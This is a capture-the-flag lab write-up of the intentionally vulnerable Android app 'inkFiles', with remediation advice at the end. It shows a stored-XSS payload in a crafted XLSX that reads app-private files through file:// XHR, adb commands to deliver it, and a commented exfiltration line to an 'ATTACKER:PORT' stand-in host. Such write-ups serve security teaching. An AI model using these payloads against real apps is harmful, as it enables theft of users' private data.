# inkFiles — Mobile Hacking Lab Writeup

**Category:** Android Application Security
**Vulnerability:** Stored XSS in a WebView document previewer → arbitrary local file read → data exfiltration
**Flag:** `MHL{sleeve_straw_deputy}`

---

## Summary

inkFiles is a React Native (Hermes) file manager that previews Office documents (XLSX, DOCX, PPTX) inside a WebView. The XLSX previewer renders untrusted spreadsheet content into the DOM with `innerHTML`. By crafting a malicious XLSX whose cell carries an HTML payload, an attacker achieves JavaScript execution inside the previewer WebView. Because the WebView may read `file://` resources, the injected script reads the app's private files (which run with the app's own privileges) and exfiltrates them — fully remote, just by getting the victim to open a shared file.

The exploit reads `/data/data/com.mobilehackinglab.inkfiles/files/flag.txt` and prints it on screen.

---

## 1. Reconnaissance

Pull the APK from the device and unzip it. The native libraries reveal a **React Native** app with the **Hermes** engine, and the app logic lives in `assets/index.android.bundle` (Hermes bytecode):

```
lib/arm64-v8a/libreactnative.so
lib/arm64-v8a/libhermesvm.so
assets/index.android.bundle
```

Each file type is previewed by a small HTML/JS viewer bundled in `assets/`:

```
assets/xlsx_viewer/viewer.html
assets/xlsx_viewer/xlsx.core.min.js   (SheetJS 0.20.3)
assets/docx_viewer/...
assets/pptx_viewer/...
```

### AndroidManifest — the entry point

```xml
<activity android:name="com.mobilehackinglab.inkfiles.FilePreviewActivity"
          android:exported="true" ...>
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <data android:scheme="file"/>
    <data android:scheme="content"/>
    <data android:mimeType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"/>
    ...
  </intent-filter>
</activity>
```

`FilePreviewActivity` is **exported** and handles `VIEW` intents for XLSX files via `file://` and `content://`. Any other app (or a file the victim opens) can drive the previewer — this is the *remote* delivery vector.

Relevant permissions: `INTERNET`, `MANAGE_EXTERNAL_STORAGE`, and `android:usesCleartextTraffic="true"`.

---

## 2. The vulnerability

`assets/xlsx_viewer/viewer.html`:

```js
function renderWorkSheet(workbook, sheetName) {
    const worksheet = workbook.Sheets[sheetName];
    const table = XLSX.utils.sheet_to_html(worksheet);   // HTML built from cell data
    document.getElementById("document-container").innerHTML = table;   // no sanitization
}
```

The spreadsheet contents are converted to an HTML table and injected with `innerHTML`.

### SheetJS escaping — the `.h` field

`XLSX.utils.sheet_to_html` **escapes** ordinary cell values (`.v` / `.w`), but it inserts the cell's **`.h` (rich-text HTML) field verbatim**:

| Cell source in `sharedStrings.xml` | Resulting `.h` | Rendered `<td>` |
|---|---|---|
| `<si><t>PAYLOAD</t></si>` (plain) | escaped | `&lt;img ...&gt;` (safe) |
| `<si><r><t>PAYLOAD</t></r></si>` (**rich text**) | **raw** | `<img ...>` (**XSS**) |

So a shared string stored as a **rich-text run** with an HTML-entity-encoded payload is decoded by SheetJS and placed raw into `.h`, then into the DOM.

### Content-Security-Policy — what it allows and blocks

`viewer.html` sets a CSP via `<meta http-equiv>`:

```
default-src 'self'; script-src 'self' 'unsafe-inline';
style-src 'self' 'unsafe-inline'; connect-src file:;
img-src 'none'; media-src 'none'; frame-src 'none'; object-src 'none'; ...
```

Two consequences decide the exploit:

- `script-src 'self' 'unsafe-inline'` → **inline event handlers run** (e.g. `onerror`), but there is **no `'unsafe-eval'`** → `eval()` / `atob()`+eval / `Function()` are **blocked**. The payload must be written **inline**, not as `eval(atob(...))`.
- `connect-src file:` → `XMLHttpRequest` to `file://` URLs is **allowed** — the primitive for reading local files.

---

## 3. Exploitation

### Injection vector

A rich-text shared string whose `<t>` holds the entity-encoded HTML:

```xml
<si><r><t xml:space="preserve">&lt;img src=x onerror="JS"&gt;</t></r></si>
```

`<img src=x>` fails to load → `onerror` fires → the inline JS runs (no `eval`, so it survives CSP).

### Payload (read private file, display on screen)

```js
var x = new XMLHttpRequest();
x.open('GET', 'file:///data/data/com.mobilehackinglab.inkfiles/files/flag.txt', true);
x.onreadystatechange = function () {
  if (x.readyState == 4) {
    var d = x.responseText;
    document.title = d;
    document.body.innerHTML = '<pre>' + d.replace(/</g, '&lt;') + '</pre>';
    // optional OOB exfil (INTERNET + cleartext are allowed):
    // location.href = 'http://ATTACKER:PORT/?d=' + encodeURIComponent(d);
  }
};
x.send();
```

Only single quotes are used inside, so the whole handler sits cleanly inside a double-quoted `onerror="..."`.

Generate the malicious XLSX with [`gen_exploit.py`](./gen_exploit.py):

```bash
python3 gen_exploit.py                                  # read flag.txt, show on screen
python3 gen_exploit.py /path/to/file http://IP:8000     # read any file, also exfil
```

### Delivery

Drop the file on the device and fire the `VIEW` intent at the exported activity:

```bash
adb push exploit.xlsx /sdcard/Download/
adb shell am start -a android.intent.action.VIEW \
  -n com.mobilehackinglab.inkfiles/.FilePreviewActivity \
  -t application/vnd.openxmlformats-officedocument.spreadsheetml.sheet \
  -d file:///storage/emulated/0/Download/exploit.xlsx
```

(Opening the file from any file manager / share sheet works too — that is the realistic "shared malicious file" scenario.)

---

## 4. Result

The previewer runs the payload, reads the app-private flag, and renders it:

```
file:///data/data/com.mobilehackinglab.inkfiles/files/flag.txt
  status=200  len=24
MHL{sleeve_straw_deputy}
```

**Flag:** `MHL{sleeve_straw_deputy}`

Screenshots in [`screenshots/`](./screenshots):
- `01-xss-works.png` — minimal payload proving JS execution in the WebView.
- `02-flag-captured.png` — the private flag read and displayed.

---

## 5. Root causes & remediation

- **Unsanitized `innerHTML`.** Don't feed `sheet_to_html` output to `innerHTML`; render with safe DOM APIs, or drop the `.h` field / escape it.
- **Over-permissive CSP.** `connect-src file:` enables arbitrary local-file reads from the previewer. Scope it to only what the viewer needs, and tighten `img-src`/`connect-src`.
- **WebView file access.** Set `allowFileAccessFromFileURLs` / `allowUniversalAccessFromFileURLs` to `false`; restrict read access to the single file being previewed.
- **Exported component.** `FilePreviewActivity` accepts arbitrary external files; validate/limit what it will open and from whom.

---

## Tooling

- `androguard` — decode `AndroidManifest.xml`
- `unzip` / `strings` — inspect the React Native / Hermes APK
- `node` + the app's own `xlsx.core.min.js` — confirm `sheet_to_html` escaping behaviour
- `python zipfile` — assemble the malicious XLSX

> Lab: Mobile Hacking Lab — *inkFiles*. Written up for educational purposes against an intentionally vulnerable training app.
